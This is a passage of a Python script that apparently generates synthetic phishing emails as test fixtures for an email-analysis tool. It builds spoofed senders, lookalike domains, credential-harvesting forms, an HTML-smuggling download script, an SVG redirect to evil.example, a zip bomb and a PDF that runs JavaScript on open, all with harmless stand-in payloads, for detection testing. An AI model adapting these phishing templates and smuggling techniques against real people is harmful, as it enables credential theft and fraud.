"""Build the synthetic email corpus in tests/corpus/samples/.

Every sample is made up. Senders use real brand names (that is what phishing
imitates) or .example domains. IP addresses come from documentation ranges
(RFC 5737), and nothing here is live malware.

    python tests/corpus/generate.py      # rewrite the samples

tests/test_corpus.py fails if the committed samples drift from this script.
"""

from __future__ import annotations

import base64
import io
import ipaddress
import zipfile
from dataclasses import dataclass
from pathlib import Path
from urllib.parse import quote

SAMPLES_DIR = Path(__file__).parent / "samples"
FIXTURES_DIR = Path(__file__).parent.parent / "fixtures"

RCPT = "reader@recipient.example"
MX = "mx.recipient.example"


@dataclass(frozen=True)
class Sample:
    name: str
    description: str
    raw: bytes
    expect: frozenset[str]
    forbid: frozenset[str] = frozenset()
    org_domains: tuple[str, ...] = ()  # passed as --org-domain when analysing
    # False when the bytes depend on the local zlib (compressed images, deflated ZIPs):
    # zlib and zlib-ng compress differently, so only the analysis result is compared.
    deterministic: bool = True


def _eml(headers: list[str], body: str) -> bytes:
    text = "\n".join(headers) + "\n\n" + body.strip("\n") + "\n"
    return text.replace("\n", "\r\n").encode("utf-8")


def _final_hops(from_host: str, ip: str, smtp_id: str, when: str) -> list[str]:
    """The two Received headers your own mail system adds (newest first)."""
    return [
        f"Received: from {MX} (localhost [127.0.0.1])\n\tby mailstore.recipient.example "
        f"(Dovecot) with LMTP id L{smtp_id}\n\tfor <{RCPT}>; {when}",
        f"Received: from {from_host} ({from_host} [{ip}])\n\tby {MX} (Postfix) with ESMTPS "
        f"id {smtp_id}\n\tfor <{RCPT}>; {when}",
    ]


_PLAIN = ["MIME-Version: 1.0", 'Content-Type: text/plain; charset="utf-8"']


def legit_newsletter() -> Sample:
    headers = [
        "Return-Path: <bounces@news.northwind-books.example>",
        f"Delivered-To: {RCPT}",
        f"Received: from {MX} (localhost [127.0.0.1])\n\tby mailstore.recipient.example "
        f"(Dovecot) with LMTP id LnW1\n\tfor <{RCPT}>; Tue, 02 Jun 2026 09:15:06 +0000",
        f"Authentication-Results: {MX};\n"
        "\tspf=pass (sender IP is 198.51.100.20) smtp.mailfrom=news.northwind-books.example;\n"
        "\tdkim=pass header.d=northwind-books.example header.s=nw2026;\n"
        "\tdmarc=pass (p=reject) header.from=northwind-books.example",
        "Received: from mail.northwind-books.example (mail.northwind-books.example "
        f"[198.51.100.20])\n\tby {MX} (Postfix) with ESMTPS id 4Xk2LmQ7\n\tfor <{RCPT}>; "
        "Tue, 02 Jun 2026 09:15:04 +0000",
        "Received: from app01.internal.northwind-books.example (app01 [10.1.2.3])\n"
        "\tby mail.northwind-books.example (Postfix) with ESMTP id 9F1A\n"
        f"\tfor <{RCPT}>; Tue, 02 Jun 2026 09:15:01 +0000",
        "From: Northwind Books <news@northwind-books.example>",
        f"To: {RCPT}",
        "Subject: Your June reading list",
        "Date: Tue, 02 Jun 2026 09:15:00 +0000",
        "Message-ID: <20260602091500.1234@northwind-books.example>",
        "MIME-Version: 1.0",
        'Content-Type: multipart/alternative; boundary="nw-boundary"',
    ]
    body = """
--nw-boundary
Content-Type: text/plain; charset="utf-8"

Hello reader, here are five books we think you will enjoy this month.

--nw-boundary
Content-Type: text/html; charset="utf-8"

<html><body>
<p><img src="https://cdn.northwind-books.example/logo.png" width="120" height="40"
  alt="Northwind"></p>
<p>Hello reader, here are five books we think you will enjoy this month.</p>
<p><a href="https://www.northwind-books.example/june">See the list at
  northwind-books.example</a></p>
<p><a href="https://www.northwind-books.example/unsubscribe">Unsubscribe</a></p>
</body></html>

--nw-boundary--
"""
    return Sample(
        "legit_newsletter",
        "A normal newsletter: SPF, DKIM and DMARC pass and are aligned; sane server path.",
        _eml(headers, body),
        expect=frozenset({"auth.spf.pass", "auth.dkim.pass", "auth.dmarc.pass"}),
        forbid=frozenset(
            {
                "header.reply_to.domain_mismatch",
                "header.return_path.domain_mismatch",
                "header.display_name.brand_mismatch",
                "header.display_name.embedded_address",
                "auth.dkim.unaligned",
                "auth.results.conflicting",
                "received.time_backwards",
                "header.date.future",
                "url.text_mismatch",
                "domain.lookalike",
                "domain.lookalike_own",
                "domain.brand_in_name",
                "html.form",
                "html.script",
                "html.tracking_pixel",
                "html.hidden_text",
                "language.urgency",
                "language.credentials",
                "language.payment",
            }
        ),
        org_domains=("northwind-books.example",),
    )


def display_name_spoof() -> Sample:
    when = "Wed, 03 Jun 2026 14:02:11 +0000"
    hops = _final_hops("mail-sor-f41.google.com", "203.0.113.41", "7QpT2", when)
    headers = [
        "Return-Path: <secure.alerts1987@gmail.com>",
        hops[0],
        f"Authentication-Results: {MX};\n"
        "\tspf=pass smtp.mailfrom=gmail.com;\n"
        "\tdkim=pass header.d=gmail.com header.s=20230601;\n"
        "\tdmarc=pass header.from=gmail.com",
        hops[1],
        'From: "PayPal Support" <secure.alerts1987@gmail.com>',
        "Reply-To: <billing-help@paypal-resolution-center.example>",
        f"To: {RCPT}",
        "Subject: Your account has been limited",
        "Date: Wed, 03 Jun 2026 14:02:05 +0000",
        "Message-ID: <CAF8x=Yq1@mail.gmail.com>",
        *_PLAIN,
    ]
    return Sample(
        "display_name_spoof",
        "Display name says PayPal; the address is a free Gmail account; replies go elsewhere.",
        _eml(headers, "We noticed unusual activity. Confirm your details within 24 hours."),
        expect=frozenset(
            {
                "header.display_name.brand_mismatch",
                "header.from.freemail",
                "header.reply_to.domain_mismatch",
                "auth.dmarc.pass",
            }
        ),
        forbid=frozenset({"auth.dkim.unaligned", "auth.results.conflicting"}),
    )


def bec_reply_to() -> Sample:
    when = "Thu, 04 Jun 2026 07:41:30 +0000"
    hops = _final_hops("mail.northwind-books.example", "198.51.100.20", "Bq91", when)
    headers = [
        "Return-Path: <ceo@northwind-books.example>",
        hops[0],
        f"Authentication-Results: {MX};\n"
        "\tspf=pass smtp.mailfrom=northwind-books.example;\n"
        "\tdkim=pass header.d=northwind-books.example header.s=nw2026;\n"
        "\tdmarc=pass header.from=northwind-books.example",
        hops[1],
        'From: "Dana Whitfield" <ceo@northwind-books.example>',
        "Reply-To: Dana Whitfield <dana.whitfield.ceo@outlook.com>",
        f"To: {RCPT}",
        "Subject: Urgent wire transfer before noon",
        "Date: Thu, 04 Jun 2026 07:41:22 +0000",
        "Message-ID: <a1b2c3@northwind-books.example>",
        *_PLAIN,
    ]
    return Sample(
        "bec_reply_to",
        "Business email compromise pattern: real company sender, replies diverted to Outlook.com.",
        _eml(headers, "I need you to process a payment today. Reply only to this email."),
        expect=frozenset({"header.reply_to.domain_mismatch", "header.reply_to.freemail"}),
        forbid=frozenset({"header.display_name.brand_mismatch", "header.from.freemail"}),
    )


def auth_fail() -> Sample:
    when = "Fri, 05 Jun 2026 22:10:44 +0000"
    hops = _final_hops("vps-221.cheap-hosting.example", "203.0.113.99", "Zz04", when)
    headers = [
        "Return-Path: <service@paypal.com>",
        hops[0],
        f"Authentication-Results: {MX};\n"
        "\tspf=fail (sender IP is 203.0.113.99) smtp.mailfrom=paypal.com;\n"
        "\tdkim=none (message not signed);\n"
        "\tdmarc=fail (p=REJECT) header.from=paypal.com",
        hops[1],
        "From: PayPal <service@paypal.com>",
        f"To: {RCPT}",
        "Subject: Receipt for your payment",
        "Date: Fri, 05 Jun 2026 22:10:40 +0000",
        "Message-ID: <x9@vps-221.cheap-hosting.example>",
        *_PLAIN,
    ]
    return Sample(
        "auth_fail",
        "Claims to be paypal.com but SPF and DMARC fail and there is no DKIM signature.",
        _eml(headers, "You sent a payment of $899.00. If this was not you, call us now."),
        expect=frozenset(
            {
                "auth.spf.fail",
                "auth.dkim.none",
                "auth.dmarc.fail",
                "header.message_id.domain_mismatch",
            }
        ),
        forbid=frozenset({"header.display_name.brand_mismatch"}),
    )


def forged_auth_results() -> Sample:
    when = "Sat, 06 Jun 2026 03:00:09 +0000"
    hops = _final_hops("relay.billing-notice.example", "203.0.113.7", "Fg55", when)
    headers = [
        "Return-Path: <bounce@billing-notice.example>",
        hops[0],
        f"Authentication-Results: {MX};\n"
        "\tspf=softfail smtp.mailfrom=billing-notice.example;\n"
        "\tdkim=none;\n"
        "\tdmarc=fail header.from=microsoft.com",
        hops[1],
        # Written by the sender, before the message reached the recipient's server:
        "Authentication-Results: mx.microsoft.com;\n"
        "\tspf=pass smtp.mailfrom=microsoft.com;\n"
        "\tdkim=pass header.d=microsoft.com;\n"
        "\tdmarc=pass header.from=microsoft.com",
        'From: "Microsoft 365" <no-reply@microsoft.com>',
        f"To: {RCPT}",
        "Subject: Your password expires today",
        "Date: Sat, 06 Jun 2026 03:00:01 +0000",
        "Message-ID: <q7@billing-notice.example>",
        *_PLAIN,
    ]
    return Sample(
        "forged_auth_results",
        "A fake 'all pass' Authentication-Results header below the real one, which fails.",
        _eml(headers, "Keep your current password: sign in within 24 hours."),
        expect=frozenset(
            {"auth.results.conflicting", "auth.spf.softfail", "auth.dmarc.fail", "auth.dkim.none"}
        ),
    )


def route_anomalies() -> Sample:
    headers = [
        "Return-Path: <x@cheap-mailer.example>",
        f"Received: from smtp.cheap-mailer.example (smtp.cheap-mailer.example [203.0.113.150])\n"
        f"\tby {MX} (Postfix) with ESMTP id Ra03\n\tfor <{RCPT}>; Tue, 02 Jun 2026 11:00:00 +0000",
        f"Authentication-Results: {MX}; spf=neutral smtp.mailfrom=cheap-mailer.example; "
        "dkim=none; dmarc=none header.from=cheap-mailer.example",
        "Received: from hop2.cheap-mailer.example ([203.0.113.151])\n"
        "\tby smtp.cheap-mailer.example with ESMTP id Ra02; Tue, 02 Jun 2026 08:30:00 +0000",
        "Received: from client ([192.168.7.20])\n"
        "\tby hop2.cheap-mailer.example with ESMTP id Ra01; Tue, 02 Jun 2026 09:00:00 +0000",
        'From: "accounts@yourbank.example" <x@cheap-mailer.example>',
        f"To: {RCPT}",
        "Subject: Statement available",
        "Date: Fri, 05 Jun 2026 09:00:00 +0000",
        "Message-ID: <r1@cheap-mailer.example>",
        *_PLAIN,
    ]
    return Sample(
        "route_anomalies",
        "Timestamps run backwards, one hop waits hours, the Date is in the future, and the "
        "display name shows a different address.",
        _eml(headers, "Your statement is ready."),
        expect=frozenset(
            {
                "received.time_backwards",
                "received.long_delay",
                "header.date.future",
                "header.display_name.embedded_address",
                "auth.spf.neutral",
                "auth.dmarc.none",
            }
        ),
    )


def minimal_headers() -> Sample:
    headers = ["To: reader@recipient.example", "Subject: hi", *_PLAIN]
    return Sample(
        "minimal_headers",
        "No From, Date, Message-ID, Received or Authentication-Results headers.",
        _eml(headers, "hello"),
        expect=frozenset(
            {
                "header.from.missing",
                "header.date.missing",
                "received.missing",
                "auth.results.missing",
            }
        ),
    )


def hostile_subject() -> Sample:
    """The subject decodes to a terminal escape sequence and a right-to-left override."""
    evil = "Invoice \x1b[2J\x1b[31mPAID\u202etxt.exe"
    encoded = base64.b64encode(evil.encode("utf-8")).decode("ascii")
    when = "Sun, 07 Jun 2026 10:00:00 +0000"
    hops = _final_hops("mail.northwind-books.example", "198.51.100.20", "Hs01", when)
    headers = [
        hops[0],
        f"Authentication-Results: {MX}; spf=pass smtp.mailfrom=northwind-books.example; "
        "dkim=pass header.d=northwind-books.example; "
        "dmarc=pass header.from=northwind-books.example",
        hops[1],
        "From: Accounts <accounts@northwind-books.example>",
        f"To: {RCPT}",
        f"Subject: =?utf-8?b?{encoded}?=",
        "Date: Sun, 07 Jun 2026 09:59:58 +0000",
        "Message-ID: <h1@northwind-books.example>",
        *_PLAIN,
    ]
    return Sample(
        "hostile_subject",
        "Subject hides a terminal escape sequence and a bidi override; output must escape them.",
        _eml(headers, "See attached."),
        expect=frozenset({"auth.dmarc.pass"}),
    )


def _html_mail(headers: list[str], text: str, html: str) -> bytes:
    body = f"""
--alt-boundary
Content-Type: text/plain; charset="utf-8"

{text.strip()}

--alt-boundary
Content-Type: text/html; charset="utf-8"

{html.strip()}

--alt-boundary--
"""
    return _eml(
        [
            *headers,
            "MIME-Version: 1.0",
            'Content-Type: multipart/alternative; boundary="alt-boundary"',
        ],
        body,
    )


def _delivered(sender_host: str, ip: str, smtp_id: str, when: str, auth: str) -> list[str]:
    hops = _final_hops(sender_host, ip, smtp_id, when)
    return [hops[0], f"Authentication-Results: {MX}; {auth}", hops[1]]


def lookalike_sender() -> Sample:
    headers = [
        *_delivered(
            "mail.paypa1.com",
            "203.0.113.60",
            "La01",
            "Mon, 08 Jun 2026 08:00:05 +0000",
            "spf=pass smtp.mailfrom=paypa1.com; dkim=pass header.d=paypa1.com; "
            "dmarc=pass header.from=paypa1.com",
        ),
        "From: PayPal <service@paypa1.com>",
        f"To: {RCPT}",
        "Subject: Action required: verify your account",
        "Date: Mon, 08 Jun 2026 08:00:01 +0000",
        "Message-ID: <l1@paypa1.com>",
    ]
    html = """
<html><body>
<p>We noticed unusual activity. Please verify your account within 24 hours.</p>
<p><a href="https://paypa1.com/signin">https://www.paypal.com/signin</a></p>
</body></html>
"""
    return Sample(
        "lookalike_sender",
        "Sender and link use paypa1.com (digit one); the link text shows paypal.com.",
        _html_mail(headers, "Please verify your account within 24 hours.", html),
        expect=frozenset(
            {
                "domain.lookalike",
                "url.text_mismatch",
                "language.urgency",
                "language.credentials",
                "header.display_name.brand_mismatch",
            }
        ),
    )


def homoglyph_sender() -> Sample:
    domain = "\u0430pple.com".encode("idna").decode("ascii")  # Cyrillic a + "pple"
    headers = [
        *_delivered(
            f"mail.{domain}",
            "203.0.113.61",
            "Hg01",
            "Mon, 08 Jun 2026 09:00:05 +0000",
            f"spf=pass smtp.mailfrom={domain}; dkim=none; dmarc=none header.from={domain}",
        ),
        f"From: Apple <id@{domain}>",
        f"To: {RCPT}",
        "Subject: Your Apple ID was used to sign in",
        "Date: Mon, 08 Jun 2026 09:00:01 +0000",
        f"Message-ID: <h1@{domain}>",
    ]
    html = (
        f'<html><body><p>Not you? <a href="https://{domain}/lock">Lock your account</a></p>'
        "</body></html>"
    )
    return Sample(
        "homoglyph_sender",
        "apple.com spelled with a Cyrillic letter a (shown in punycode as xn--pple-43d.com).",
        _html_mail(headers, "Not you? Lock your account.", html),
        expect=frozenset(
            {
                "domain.lookalike",
                "domain.mixed_script",
                "url.idn_host",
                "header.display_name.brand_mismatch",
            }
        ),
    )


def link_tricks() -> Sample:
    obfuscated = int(ipaddress.ip_address("203.0.113.150"))
    headers = [
        *_delivered(
            "mail.northwind-books.example",
            "198.51.100.20",
            "Lt01",
            "Tue, 09 Jun 2026 10:00:05 +0000",
            "spf=pass smtp.mailfrom=northwind-books.example; "
            "dkim=pass header.d=northwind-books.example; "
            "dmarc=pass header.from=northwind-books.example",
        ),
        "From: Shared Documents <docs@northwind-books.example>",
        f"To: {RCPT}",
        "Subject: Documents shared with you",
        "Date: Tue, 09 Jun 2026 10:00:01 +0000",
        "Message-ID: <lt1@northwind-books.example>",
    ]
    html = f"""
<html><body>
<ul>
<li><a href="http://203.0.113.80/paypal/login.php">Open document 1</a></li>
<li><a href="http://{obfuscated}/doc">Open document 2</a></li>
<li><a href="https://bit.ly/3xAmPlE">Open document 3</a></li>
<li><a href="https://www.paypal.com@203.0.113.9/login">Open document 4</a></li>
<li><a href="data:text/html;base64,PGgxPkxvZ2luPC9oMT4=">Open document 5</a></li>
<li><a href="jav&#x09;ascript:alert(1)">Open document 6</a></li>
<li><a href="smb://203.0.113.10/share/doc.pdf">Open document 7</a></li>
<li><a href="https://files.northwind-books.example:8443/doc">Open document 8</a></li>
<li><a href="https://paypal.com.account-review.example/">Review account</a></li>
</ul>
</body></html>
"""
    return Sample(
        "link_tricks",
        "One link of each kind: raw IP, decimal IP, shortener, user@host, data:, javascript:, "
        "smb:, odd port, brand name inside another domain.",
        _html_mail(headers, "Documents were shared with you.", html),
        expect=frozenset(
            {
                "url.ip_host",
                "url.obfuscated_ip",
                "url.shortener",
                "url.userinfo",
                "url.data_uri",
                "url.script_uri",
                "url.unusual_scheme",
                "url.unusual_port",
                "domain.brand_in_name",
            }
        ),
        forbid=frozenset({"url.text_mismatch"}),
    )


def rewritten_links() -> Sample:
    evil_1 = "https://login-micr0soft.example/auth?client=office"
    evil_2 = "https://evil-docs.example/view?id=7"
    safelinks = (
        "https://eur01.safelinks.protection.outlook.com/?url="
        + quote(evil_1, safe="")
        + "&data=05%7C02%7Cx&reserved=0"
    )
    proofpoint = (
        "https://urldefense.proofpoint.com/v2/url?u="
        + quote(evil_2, safe="/")
        .replace("-", "%2D")
        .replace("_", "%5F")
        .replace("%", "-")
        .replace("/", "_")
        + "&d=DwMFaQ&c=abc&r=def"
    )
    headers = [
        *_delivered(
            "relay.recipient-gateway.example",
            "198.51.100.77",
            "Rw01",
            "Wed, 10 Jun 2026 07:00:05 +0000",
            "spf=softfail smtp.mailfrom=office-notify.example; dkim=none; "
            "dmarc=none header.from=office-notify.example",
        ),
        '"Microsoft 365" <notify@office-notify.example>',
        f"To: {RCPT}",
        "Subject: You have 3 messages on hold",
        "Date: Wed, 10 Jun 2026 07:00:01 +0000",
        "Message-ID: <rw1@office-notify.example>",
    ]
    headers[3] = "From: " + headers[3]
    html = f"""
<html><body>
<p><a href="{safelinks}">https://outlook.office.com/mail/</a></p>
<p><a href="{proofpoint}">View held messages</a></p>
</body></html>
"""
    return Sample(
        "rewritten_links",
        "Links rewritten by Microsoft Safe Links and Proofpoint; Albireo shows where they "
        "really go.",
        _html_mail(headers, "You have messages on hold.", html),
        expect=frozenset(
            {
                "url.wrapped",
                "url.text_mismatch",
                "domain.brand_in_name",
                "header.display_name.brand_mismatch",
            }
        ),
    )


def html_tricks() -> Sample:
    headers = [
        *_delivered(
            "smtp.cheap-mailer.example",
            "203.0.113.150",
            "Ht01",
            "Thu, 11 Jun 2026 12:00:05 +0000",
            "spf=pass smtp.mailfrom=cheap-mailer.example; dkim=none; "
            "dmarc=none header.from=cheap-mailer.example",
        ),
        "From: IT Helpdesk <helpdesk@cheap-mailer.example>",
        f"To: {RCPT}",
        "Subject: Mailbox quota exceeded",
        "Date: Thu, 11 Jun 2026 12:00:01 +0000",
        "Message-ID: <ht1@cheap-mailer.example>",
    ]
    html = """
<html><head><meta http-equiv="refresh" content="30;url=https://collect.cheap-mailer.example/q">
<script>document.title = "x";</script></head>
<body>
<div style="display: none">Quarterly newsletter about gardening and weather forecasts</div>
<p>Your mailbox is full. Sign in to keep receiving email.</p>
<form action="https://collect.cheap-mailer.example/post" method="post">
<input name="email"><input type="password" name="pw"><input type="submit">
</form>
<img src="https://track.cheap-mailer.example/o.gif?id=ab12" width="1" height="1">
</body></html>
"""
    return Sample(
        "html_tricks",
        "A password form inside the email, a tracking pixel, hidden filler text, a script "
        "and an automatic redirect.",
        _html_mail(headers, "Your mailbox is full.", html),
        expect=frozenset(
            {
                "html.form",
                "html.form_password",
                "html.tracking_pixel",
                "html.hidden_text",
                "html.script",
                "html.meta_refresh",
                "language.credentials",
            }
        ),
    )


def own_org_lookalike() -> Sample:
    headers = [
        *_delivered(
            "mail.northwind-b00ks.example",
            "203.0.113.70",
            "Oo01",
            "Fri, 12 Jun 2026 08:30:05 +0000",
            "spf=pass smtp.mailfrom=northwind-b00ks.example; "
            "dkim=pass header.d=northwind-b00ks.example; "
            "dmarc=pass header.from=northwind-b00ks.example",
        ),
        '"Dana Whitfield" <ceo@northwind-b00ks.example>',
        f"To: {RCPT}",
        "Subject: Quick favour",
        "Date: Fri, 12 Jun 2026 08:30:01 +0000",
        "Message-ID: <oo1@northwind-b00ks.example>",
        *_PLAIN,
    ]
    headers[3] = "From: " + headers[3]
    return Sample(
        "own_org_lookalike",
        "The sender imitates your own organisation (northwind-b00ks with zeros). Needs "
        "--org-domain northwind-books.example.",
        _eml(headers, "Are you at your desk? I need you to buy gift cards for a client today."),
        expect=frozenset({"domain.lookalike_own", "language.payment"}),
        org_domains=("northwind-books.example",),
    )


# --- Attachments (milestone M3) -------------------------------------------------------

# Harmless stand-ins: correct magic bytes, no working code.
FAKE_PE = b"MZ" + b"\x00" * 62 + b"Albireo test stand-in. This is not a program.\n"
FAKE_LNK = b"L\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 68 + b"Albireo test stand-in.\n"
FIXED_ZIP_TIME = (2026, 6, 1, 0, 0, 0)


@dataclass(frozen=True)
class Attachment:
    filename: str
    content_type: str
    data: bytes
    inline: bool = False
    content_id: str | None = None


def _filename_params(filename: str) -> str:
    if filename.isascii():
        return f'filename="{filename}"'
    return "filename*=utf-8''" + quote(filename, safe="")


def _with_attachments(headers: list[str], text: str, attachments: list[Attachment]) -> bytes:
    parts = [f'--mix-boundary\nContent-Type: text/plain; charset="utf-8"\n\n{text.strip()}\n']
    for att in attachments:
        disposition = "inline" if att.inline else "attachment"
        encoded = base64.encodebytes(att.data).decode("ascii").strip()
        lines = [
            "--mix-boundary",
            f"Content-Type: {att.content_type}",
            "Content-Transfer-Encoding: base64",
            f"Content-Disposition: {disposition}; {_filename_params(att.filename)}",
        ]
        if att.content_id:
            lines.append(f"Content-ID: <{att.content_id}>")
        parts.append("\n".join(lines) + "\n\n" + encoded + "\n")
    body = "\n".join(parts) + "--mix-boundary--\n"
    return _eml(
        [*headers, "MIME-Version: 1.0", 'Content-Type: multipart/mixed; boundary="mix-boundary"'],
        body,
    )


def _zip(files: list[tuple[str, bytes]], compress: bool = False) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, data in files:
            info = zipfile.ZipInfo(name, date_time=FIXED_ZIP_TIME)
            info.compress_type = zipfile.ZIP_DEFLATED if compress else zipfile.ZIP_STORED
            zf.writestr(info, data)
    return buf.getvalue()


def _mark_zip_encrypted(data: bytes) -> bytes:
    """Set the 'encrypted' flag on every entry (real encryption is not needed to test it)."""
    out = bytearray(data)
    for signature, flag_offset in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
        start = 0
        while (pos := out.find(signature, start)) != -1:
            out[pos + flag_offset] |= 0x01
            start = pos + 4
    return bytes(out)


def _qr_png(text: str) -> bytes:
    import zxingcpp
    from PIL import Image

    barcode = zxingcpp.create_barcode(text, zxingcpp.BarcodeFormat.QRCode)
    matrix = memoryview(zxingcpp.write_barcode_to_image(barcode, scale=8))
    height, width = matrix.shape
    buf = io.BytesIO()
    Image.frombytes("L", (width, height), matrix.tobytes()).save(buf, "PNG")
    return buf.getvalue()


def _pdf(objects: list[str]) -> bytes:
    """A minimal valid PDF with a correct cross-reference table."""
    out = b"%PDF-1.7\n"
    offsets = []
    for number, body in enumerate(objects, 1):
        offsets.append(len(out))
        out += f"{number} 0 obj\n{body}\nendobj\n".encode("latin-1")
    xref = len(out)
    out += f"xref\n0 {len(objects) + 1}\n0000000000 65535 f \n".encode()
    for offset in offsets:
        out += f"{offset:010d} 00000 n \n".encode()
    out += (
        f"trailer\n<< /Size {len(objects) + 1} /Root 1 0 R >>\nstartxref\n{xref}\n%%EOF\n"
    ).encode()
    return out


def _mail_headers(sender: str, subject: str, smtp_id: str, day: int) -> list[str]:
    domain = sender.rpartition("@")[2].rstrip(">")
    when = f"Mon, {day:02d} Jun 2026 10:00:05 +0000"
    return [
        *_delivered(
            f"mail.{domain}",
            "203.0.113.90",
            smtp_id,
            when,
            f"spf=pass smtp.mailfrom={domain}; dkim=none; dmarc=none header.from={domain}",
        ),
        f"From: {sender}",
        f"To: {RCPT}",
        f"Subject: {subject}",
        f"Date: Mon, {day:02d} Jun 2026 10:00:01 +0000",
        f"Message-ID: <{smtp_id}@{domain}>",
    ]


def attachment_executables() -> Sample:
    return Sample(
        "attachment_executables",
        "A program disguised as a PDF (invoice.pdf.exe) and one whose name is reversed by a "
        "right-to-left override character.",
        _with_attachments(
            _mail_headers("Billing <billing@cheap-mailer.example>", "Invoice", "Ax01", 15),
            "Please see the attached invoice.",
            [
                Attachment("Invoice_2026.pdf.exe", "application/octet-stream", FAKE_PE),
                Attachment("photo\u202egnp.scr", "application/octet-stream", FAKE_PE),
            ],
        ),
        expect=frozenset(
            {"attachment.executable", "attachment.double_extension", "attachment.bidi_filename"}
        ),
    )


def attachment_disguised() -> Sample:
    page = (
        "<html><body><h1>Secure document</h1>"
        '<form action="https://collect.cheap-mailer.example/p" method="post">'
        '<input name="email"><input type="password" name="pw"></form></body></html>'
    )
    return Sample(
        "attachment_disguised",
        "statement.pdf is really an HTML phishing page with a password form.",
        _with_attachments(
            _mail_headers("Bank <alerts@cheap-mailer.example>", "Statement", "Ad01", 15),
            "Your statement is attached.",
            [Attachment("statement.pdf", "application/pdf", page.encode())],
        ),
        expect=frozenset(
            {"attachment.type_mismatch", "attachment.html", "attachment.html_credential_form"}
        ),
    )


def html_smuggling() -> Sample:
    payload = base64.b64encode(b"Albireo test stand-in, not a disk image. " * 80).decode()
    page = f"""<html><body><p>Loading your document...</p><script>
var data = atob("{payload}");
var bytes = new Uint8Array(data.length);
for (var i = 0; i < data.length; i++) {{ bytes[i] = data.charCodeAt(i); }}
var blob = new Blob([bytes], {{type: "application/octet-stream"}});
var a = document.createElement("a");
a.href = URL.createObjectURL(blob);
a.download = "Invoice.iso";
a.click();
</script></body></html>"""
    svg = (
        '<svg xmlns="http://www.w3.org/2000/svg" onload="location.href=\'https://evil.example/\'">'
        "<script>void 0;</script></svg>"
    )
    return Sample(
        "html_smuggling",
        "An HTML attachment builds a file in the browser and saves it; an SVG with script.",
        _with_attachments(
            _mail_headers("Docs <docs@cheap-mailer.example>", "Shared file", "Hs02", 16),
            "Open the attachment to view the document.",
            [
                Attachment("Document.html", "text/html", page.encode()),
                Attachment("logo.svg", "image/svg+xml", svg.encode()),
            ],
        ),
        expect=frozenset(
            {
                "attachment.html_smuggling",
                "attachment.html_obfuscated_script",
                "attachment.svg_active",
                "attachment.html",
            }
        ),
    )


def archives() -> Sample:
    inner = _zip([("tools/run.js", b"// Albireo test stand-in\n")])
    outer = _zip([("Invoice.pdf.lnk", FAKE_LNK), ("more.zip", inner)])
    locked = _mark_zip_encrypted(_zip([("Payment.docm", b"Albireo test stand-in\n")]))
    bomb = _zip([("zeros.bin", b"\x00" * (3 * 1024 * 1024))], compress=True)
    return Sample(
        "archives",
        "A ZIP hiding a shortcut and a nested ZIP with a script, a password-protected ZIP, "
        "and a small zip bomb (3 MB of zeros, ratio over 100:1).",
        _with_attachments(
            _mail_headers("Courier <track@cheap-mailer.example>", "Delivery", "Ar01", 17),
            "Password for the archive: 1234",
            [
                Attachment("Delivery.zip", "application/zip", outer),
                Attachment("Payment.zip", "application/zip", locked),
                Attachment("logs.zip", "application/zip", bomb),
            ],
        ),
        expect=frozenset(
            {
                "attachment.shortcut",
                "attachment.double_extension",
                "attachment.script",
                "attachment.archive_encrypted",
                "attachment.archive_bomb",
            }
        ),
        deterministic=False,
    )


def quishing() -> Sample:
    png = _qr_png("https://paypa1-login.example/m?id=7")
    from PIL import Image

    pdf_buf = io.BytesIO()
    Image.open(io.BytesIO(_qr_png("https://evil-docs.example/scan"))).save(pdf_buf, "PDF")
    headers = _mail_headers("Security <security@cheap-mailer.example>", "MFA reset", "Qr01", 18)
    return Sample(
        "quishing",
        "QR codes in an inline image and inside a PDF point to phishing sites.",
        _with_attachments(
            headers,
            "Scan the code with your phone to verify your account within 24 hours.",
            [
                Attachment("qr.png", "image/png", png, inline=True, content_id="qr@x"),
                Attachment("MFA-instructions.pdf", "application/pdf", pdf_buf.getvalue()),
            ],
        ),
        expect=frozenset(
            {
                "attachment.qr_code",
                "domain.brand_in_name",
                "language.credentials",
                "language.urgency",
            }
        ),
        deterministic=False,
    )


def pdf_tricks() -> Sample:
    pdf = _pdf(
        [
            "<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>",
            "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
            "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Annots [5 0 R] >>",
            '<< /Type /Action /S /J#61vaScript /JS (app.alert\\("Albireo test"\\);) >>',
            "<< /Type /Annot /Subtype /Link /Rect [0 0 100 100] "
            "/A << /S /URI /URI (http://203.0.113.80/login) >> >>",
        ]
    )
    return Sample(
        "pdf_tricks",
        "A PDF that runs JavaScript on open (keyword hidden as /J#61vaScript) and links to "
        "a raw IP address.",
        _with_attachments(
            _mail_headers("Fax <fax@cheap-mailer.example>", "New fax", "Pd01", 19),
            "You have received a fax.",
            [Attachment("fax.pdf", "application/pdf", pdf)],
        ),
        expect=frozenset(
            {
                "attachment.pdf.javascript",
                "attachment.pdf.auto_action",
                "attachment.pdf.obfuscated_names",
                "url.ip_host",
            }
        ),
    )


def office_macros() -> Sample:
    fixtures = FIXTURES_DIR / "oletools"
    office = [
        ("sample_with_vba.ppt", "application/vnd.ms-powerpoint"),
        ("oleform-PR314.docm", "application/vnd.ms-word.document.macroEnabled.12"),
        ("excel4_sample_macro.xlsm", "application/vnd.ms-excel.sheet.macroEnabled.12"),
        ("encrypted.docx", "application/vnd.openxmlformats-officedocument"),
    ]
    return Sample(
        "office_macros",
        "Benign Office files from the oletools test suite: VBA macros, an Excel 4 macro "
        "sheet and an encrypted document.",
        _with_attachments(
            _mail_headers("HR <hr@cheap-mailer.example>", "Documents", "Om01", 20),
            "Enable editing and content to view the documents.",
            [Attachment(n, t, (fixtures / n).read_bytes()) for n, t in office],
        ),
        expect=frozenset(
            {
                "attachment.office.macros",
                "attachment.office.xlm_macros",
                "attachment.office.encrypted",
                "attachment.office.event_macros",
            }
        ),
        forbid=frozenset({"attachment.office.autoexec"}),  # Action_Click is not run on open
    )


def remote_template() -> Sample:
    content_types = (
        '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/'
        'package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/>'
        "</Types>"
    )
    settings_rels = (
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.'
